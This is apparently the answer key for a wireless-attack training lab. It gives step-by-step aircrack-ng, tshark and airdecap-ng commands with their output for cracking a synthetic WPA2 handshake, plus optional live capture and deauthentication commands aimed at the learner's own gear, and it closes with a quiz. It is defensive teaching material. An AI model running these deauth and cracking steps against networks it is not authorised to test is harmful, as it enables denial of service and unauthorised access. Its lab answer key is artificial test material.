# Answers: Aircrack-ng Essentials — worked solutions

Course: PEN-210 (Wireless Network Attacks) · Module 07 · Level 200 (OSWP)

These are full worked solutions for `lab/README.md`, against the shipped `lab/handshake-lab.pcap` and
`lab/wordlist.txt`. Run every command from the `lab/` directory. The capture is deterministic (built by
`generate_handshake.py`, `scapy==2.6.1`) and the toolchain is pinned to **aircrack-ng 1.7** and
**tshark/Wireshark 4.2.x**, so your values will match exactly.

### Flag summary

| Flag | Value | Where it comes from |
|------|-------|---------------------|
| FLAG 1 | BSSID `02:00:5e:07:ac:01`, channel `6` | AP identity + DS Parameter Set in the beacon |
| FLAG 2 | ESSID `PEN210-AIRLAB` | SSID element in the beacon (the PMK salt) |
| FLAG 3 | passphrase `skyhammer77` | recovered by `aircrack-ng` from the 4-way handshake |

Derived Master Key (PMK) for the passphrase:
`79CEA8692A7155BA47F555422117A597 F66F35C4F43F5C15BD48A5F1B72D2AFA`.

---

## Exercise 1 — Inventory the capture

A one-line summary with aircrack-ng, then the full frame list:

```bash
$ aircrack-ng handshake-lab.pcap
Read 11 packets.

   #  BSSID              ESSID                     Encryption
   1  02:00:5E:07:AC:01  PEN210-AIRLAB             WPA (1 handshake)

$ tshark -r handshake-lab.pcap -T fields -e wlan.fc.type | sort | uniq -c
   7 0            # management
   4 2            # data (the EAPOL handshake rides in data frames)
```

Isolate the handshake:

```bash
$ tshark -r handshake-lab.pcap -Y eapol
 8 ... 02:00:5e:07:ac:01 -> 02:00:5e:07:ac:02 EAPOL Key (Message 1 of 4)
 9 ... 02:00:5e:07:ac:02 -> 02:00:5e:07:ac:01 EAPOL Key (Message 2 of 4)
10 ... 02:00:5e:07:ac:01 -> 02:00:5e:07:ac:02 EAPOL Key (Message 3 of 4)
11 ... 02:00:5e:07:ac:02 -> 02:00:5e:07:ac:01 EAPOL Key (Message 4 of 4)
```

The 11 frames are: 3 beacons, 2 Open System authentication, 1 association request, 1 association response
(7 management), and 4 EAPOL-Key frames carried in data frames (the complete 4-way handshake).

**Result:** 11 frames total; management = 7, data = 4; one complete 4-way handshake present.
Success condition met.

---

## Exercise 2 — Identify the target (FLAG 1 and FLAG 2)

aircrack-ng's table already gives BSSID, ESSID and encryption (WPA). Read the channel from the beacon's DS
Parameter Set:

```bash
$ tshark -r handshake-lab.pcap -Y "wlan.fc.type_subtype==0x08" \
         -T fields -e wlan.bssid -e wlan.ssid -e wlan.ds.current_channel | head -1
02:00:5e:07:ac:01   PEN210-AIRLAB   6
```

Confirm the cipher/auth is WPA2-PSK / CCMP from the RSN information element:

```bash
$ tshark -r handshake-lab.pcap -Y "wlan.fc.type_subtype==0x08" -V | \
    grep -iE "Pairwise Cipher Suite type|Auth Key Management .* type" | head
    ... Pairwise Cipher Suite type: AES (CCM) (4)
    ... Auth Key Management (AKM) type: PSK (2)
```

Pairwise cipher CCMP (AES) + AKM PSK = WPA2-Personal.

In the GUI: select a beacon, expand **IEEE 802.11 wireless management > Tagged parameters > SSID parameter
set / DS Parameter set / RSN Information**.

**FLAG 1 = BSSID `02:00:5e:07:ac:01`, channel `6`. FLAG 2 = ESSID `PEN210-AIRLAB`** (WPA2-PSK/CCMP).
Success condition met.

---

## Exercise 3 — Confirm a crackable handshake

The network table annotates the target with its handshake status:

```bash
$ aircrack-ng handshake-lab.pcap
   1  02:00:5E:07:AC:01  PEN210-AIRLAB  WPA (1 handshake)
```

`(1 handshake)` means aircrack-ng found a complete, crackable exchange. Inspect the four messages and their
Key Information field:

```bash
$ tshark -r handshake-lab.pcap -Y eapol \
         -T fields -e frame.number -e wlan_rsna_eapol.keydes.key_info
8    0x008a      # msg 1: AP->STA, carries ANonce, MIC not set
9    0x010a      # msg 2: STA->AP, carries SNonce, MIC set
10   0x13ca      # msg 3: AP->STA, MIC set (+ key data)
11   0x030a      # msg 4: STA->AP, MIC set
```

Why this is crackable: message 1 supplies the **ANonce**, message 2 supplies the **SNonce** and the first
**MIC**, and all four share the same AP/STA pair and replay counters. That is everything aircrack-ng needs to
recompute a candidate MIC — it does not need the passphrase, which is never transmitted.

**Dead end worth knowing:** a capture with only beacons/probes, or with messages from different replay
counters or a torn reconnection, will show **no** handshake and aircrack-ng will print
`No valid WPA handshakes found`. Recognising a usable handshake before you start grinding saves time.

Success condition met.

---

## Exercise 4 — Recover the passphrase (FLAG 3, the main flag)

Run the dictionary attack, pinning the BSSID so aircrack-ng does not pause to ask:

```bash
$ aircrack-ng -w wordlist.txt -b 02:00:5e:07:ac:01 handshake-lab.pcap

                               Aircrack-ng 1.7

      [00:00:00] 21/30 keys tested (...)

      KEY FOUND! [ skyhammer77 ]

      Master Key     : 79 CE A8 69 2A 71 55 BA 47 F5 55 42 21 17 A5 97
                       F6 6F 35 C4 F4 3F 5C 15 BD 48 A5 F1 B7 2D 2A FA
      Transient Key  : 4B 4C D3 73 6D EF CE 06 AF 7C 19 43 21 0F 6B AD ...
      EAPOL HMAC     : FF 3C 4D DE AD 06 7D F8 26 27 46 2C 09 56 44 FC
```

aircrack-ng derived the PMK for each candidate, expanded it to the PTK/KCK, recomputed the EAPOL MIC and
matched it against the captured MIC of message 2 (`ff3c4ddead067df82627462c095644fc`). The 21st word,
`skyhammer77`, matched.

**FLAG 3 = `skyhammer77`.** The Master Key shown equals the PMK the generator printed, confirming the
derivation. Success condition met.

Note: had the passphrase not been in `wordlist.txt`, aircrack-ng would have ended with
`Passphrase not in dictionary` — a miss means the wordlist was wrong, not that the key is unbreakable. The
attack is only as good as the wordlist (and as weak as the passphrase).

---

## Exercise 5 — Decrypt with the key and reason about the result

```bash
$ airdecap-ng -e PEN210-AIRLAB -p skyhammer77 handshake-lab.pcap
Total number of stations seen            1
Total number of packets read            11
Total number of WEP data packets         0
Total number of WPA data packets         0
Number of plaintext data packets         0
Number of decrypted WEP  packets         0
Number of decrypted WPA  packets         0
Number of bad TKIP (WPA) packets         0
Number of bad CCMP (WPA) packets         0
```

It completes cleanly and writes `handshake-lab-dec.pcap`, but **0 WPA packets are decrypted**. This is
correct and is the teaching point: `airdecap-ng` decrypts the **encrypted data frames** a client sends
*after* the handshake, using the session key it derives from the captured handshake + passphrase. The
shipped capture is handshake-only — it contains the beacon, join and the four EAPOL frames, but no
post-join CCMP data frames — so there is nothing to decrypt. "`WPA data packets 0`" tells you exactly that.

On a real capture of your own browsing over the AP, the same command would populate `handshake-lab-dec.pcap`
with cleartext DNS/HTTP/etc. that you could open in Wireshark.

**Dead end worth knowing:** mistyping the ESSID (e.g. `-e PEN210-AIR`) or the passphrase makes `airdecap-ng`
derive the wrong key and decrypt nothing — but it still exits 0 and still writes a `-dec.cap`. A silent
all-zero decrypt count usually means wrong ESSID/passphrase, not an empty capture.

Success condition met.

---

## Exercise 6 — (OPTIONAL, your own hardware) Live capture against your own AP

Example run against **your own** AP/adapter (values are illustrative):

```bash
$ sudo airmon-ng check kill
$ sudo airmon-ng start wlan0
   ... (monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
$ sudo airodump-ng wlan0mon
   # note YOUR AP's BSSID and CH from the live table, then Ctrl-C
$ sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w mycap wlan0mon
   # top-right eventually shows:  WPA handshake: AA:BB:CC:DD:EE:FF
```

Confirm offline exactly as in Exercises 1–4:

```bash
$ aircrack-ng mycap-01.cap
   1  AA:BB:CC:DD:EE:FF  <your-essid>  WPA (1 handshake)
```

**Success condition met** when `airodump-ng` reports the handshake and `aircrack-ng` shows `(1 handshake)`.
If you have no monitor-mode adapter, this exercise is optional and the shipped file already satisfied every
required flag. Only ever target your own equipment.

---

## Exercise 7 — (OPTIONAL) Capstone: force and crack your own handshake

Two terminals, both against **your own** gear:

```bash
# Terminal A: keep capturing (from Exercise 6)
$ sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w mycap wlan0mon

# Terminal B: verify injection, then deauth YOUR OWN client to force a re-key
$ sudo aireplay-ng --test wlan0mon
   ... Injection is working!
$ sudo aireplay-ng --deauth 3 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
   Sending 64 directed DeAuth ... [client reconnects] ...
# Terminal A now flashes: WPA handshake: AA:BB:CC:DD:EE:FF
```

Crack it with your own wordlist (one that contains the passphrase you set on your AP):

```bash
$ aircrack-ng -w /path/to/your-wordlist.txt -b AA:BB:CC:DD:EE:FF mycap-01.cap
   KEY FOUND! [ <your-own-passphrase> ]
```

Model pipeline summary:

> `airmon-ng start wlan0` put my own adapter into monitor mode (stage 1). `airodump-ng --bssid -c -w`
> locked on my own AP's BSSID/channel and recorded to `mycap-01.cap` (stage 2). `aireplay-ng --deauth`
> knocked my own client off so it re-handshook, giving `airodump-ng` a complete 4-way handshake to save
> (stage 3). `aircrack-ng -w -b` then recovered the passphrase offline from that handshake (stage 4), and
> `airdecap-ng -e -p` could decrypt my captured data frames with it (stage 5).

**Legality reminder:** every live command above targets equipment you own. Deauthentication is a denial of
service; never aim it at a client or AP you do not control.

---

## Self-check quiz

1. Why is WPA2-PSK cracked **offline**, and what does that imply about which single factor determines its
   security?
2. The PMK is derived with PBKDF2-HMAC-SHA1. What value is used as the **salt**, and why does that mean the
   same passphrase on two differently-named networks yields different PMKs?
3. Which fields from a captured 4-way handshake does aircrack-ng need to test a candidate passphrase?
4. You run `airodump-ng -r handshake-lab.pcap` and it errors. What is wrong, and which tools read a capture
   file offline instead?
5. In the aircrack-ng pipeline, which stages require a monitor-mode adapter and which are pure file
   processing?
6. What does `aireplay-ng --deauth` accomplish in a handshake-capture workflow, and which mitigation stops
   it from working?
7. `aircrack-ng -w list.txt -b <bssid> cap.cap` finishes with "Passphrase not in dictionary." Does that
   prove the network is secure? Why or why not?
8. `airdecap-ng` runs cleanly but reports `Number of decrypted WPA packets 0`. Give two different reasons
   this can happen.
9. Why does this whole attack not work against WPA3-SAE?
10. Which two MITRE ATT&CK techniques best describe (a) the offline aircrack-ng step and (b) the
    deauthentication used to trigger a handshake?

### Answers

1. The passphrase is never transmitted; both sides independently derive the PMK from it. An attacker
   captures the 4-way handshake once and then tries candidate passphrases **offline** (recomputing the MIC
   per guess) with no further AP contact, as fast as their hardware allows. Security therefore reduces
   almost entirely to **passphrase strength/entropy**.
2. The **SSID (network name)** is the salt. Because the salt differs, the same passphrase produces a
   different PMK on `HomeNet` than on `PEN210-AIRLAB`, which is also why precomputed tables must be built
   per-ESSID and why cracking the wrong/renamed ESSID fails.
3. The AP's **ANonce** (message 1), the station's **SNonce** (message 2), the **MAC addresses** of AP and
   station, the **ESSID** (to derive the PMK), and at least one captured **MIC** (message 2, 3 or 4) to
   compare against.
4. `airodump-ng` captures from an **interface only**; it has no file-read mode. To inspect an existing
   capture offline, use `aircrack-ng <file>` (prints the network table and handshake status) or
   `tshark`/`wireshark`.
5. **Live / needs a monitor-mode adapter:** `airmon-ng` (monitor mode), `airodump-ng` (capture),
   `aireplay-ng` (deauth/injection). **Offline / file only:** `aircrack-ng` (crack) and `airdecap-ng`
   (decrypt).
6. It injects spoofed deauthentication frames that knock a client off the AP; on reconnection the client
   performs a fresh 4-way handshake that `airodump-ng` captures, so you do not have to wait for a natural
   join. **802.11w / Management Frame Protection (PMF)** signs these frames so they cannot be forged,
   defeating the attack (mandatory in WPA3).
7. No. It only proves the correct passphrase was **not in your wordlist**. A different or larger wordlist,
   or rules/masks, might still recover it. "Not found" is a statement about the dictionary, not about the
   key's strength.
8. (a) The capture is **handshake-only** — there are no encrypted data frames to decrypt (as with the
   shipped lab file). (b) The **ESSID or passphrase was wrong**, so `airdecap-ng` derived the wrong session
   key; it still exits 0 and writes a `-dec.cap`, just with nothing decrypted.
9. WPA3-SAE (Dragonfly) is a password-authenticated key exchange: a captured exchange does not expose a
   value you can grind passphrase guesses against offline. The capture-then-dictionary model that aircrack-ng
   relies on for WPA/WPA2-PSK simply does not apply.
10. (a) **T1110.002 — Brute Force: Password Cracking** (the offline dictionary attack). (b) **T1498 Network
    Denial of Service / T1499 Endpoint Denial of Service** (the deauthentication flood). The capture itself
    maps to **T1040 Network Sniffing**.
